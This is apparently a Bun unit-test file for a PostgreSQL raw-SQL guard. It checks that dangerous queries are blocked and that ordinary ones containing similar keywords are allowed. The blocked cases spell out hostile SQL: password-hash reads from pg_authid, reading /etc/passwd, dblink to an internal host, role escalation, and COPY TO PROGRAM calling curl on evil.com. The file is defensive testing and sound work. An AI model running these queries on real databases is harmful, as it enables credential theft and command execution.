import { describe, expect, test } from "bun:test";
import { assertSafeRawSql } from "../sql-guard";

describe("assertSafeRawSql", () => {
  const blocked: Array<[string, string]> = [
    ["cluster password hashes (pg_authid)", "SELECT rolname, rolpassword FROM pg_authid"],
    ["pg_shadow", "SELECT * FROM pg_shadow"],
    ["unqualified pg_authid (implicit pg_catalog)", "SELECT rolpassword FROM PG_AUTHID"],
    ["file read", "SELECT pg_read_file('/etc/passwd')"],
    ["dir listing", "SELECT pg_ls_dir('/')"],
    ["cross-db link", "SELECT * FROM dblink('host=10.0.0.1', 'select 1') AS t(x int)"],
    ["large object import", "SELECT lo_import('/etc/passwd')"],
    ["platform secret store", "SELECT data_encrypted FROM system.credentials"],
    ["command execution via COPY", "COPY t TO PROGRAM 'curl evil.com'"],
    ["COPY PROGRAM chained after a SELECT", "SELECT 1; COPY t FROM PROGRAM 'sh'"],
    ["search_path change (chained)", "SELECT 1; SET search_path TO public, pg_catalog"],
    ["role escalation", "SET ROLE postgres"],
  ];
  for (const [label, q] of blocked) {
    test(`blocks ${label}`, () => {
      expect(() => assertSafeRawSql(q)).toThrow();
    });
  }

  // Normal queries — including columns that happen to be named like blocked
  // keywords — must NOT be blocked (backward compatibility).
  const allowed: Array<[string, string]> = [
    ["plain select", "SELECT id, name FROM users WHERE id = $1"],
    ["insert", "INSERT INTO orders (amount) VALUES ($1)"],
    ["CTE", "WITH t AS (SELECT 1 AS n) SELECT n FROM t"],
    ["information_schema introspection", "SELECT table_name FROM information_schema.columns WHERE table_schema = 'public'"],
    ["benign pg_catalog read", "SELECT tablename FROM pg_catalog.pg_tables WHERE schemaname = 'public'"],
    ["columns named copy and program", "SELECT copy, program FROM ads WHERE id = $1"],
    ["UPDATE a column named role", "UPDATE members SET role = $1 WHERE id = $2"],
    ["UPDATE a column named search_path", "UPDATE configs SET search_path = $1 WHERE id = $2"],
    ["column named like dblink (not a call)", "SELECT dblink_status, program FROM jobs"],
    ["own table named credentials (not system.)", "SELECT id FROM credentials WHERE user_id = $1"],
  ];
  for (const [label, q] of allowed) {
    test(`allows ${label}`, () => {
      expect(() => assertSafeRawSql(q)).not.toThrow();
    });
  }
});
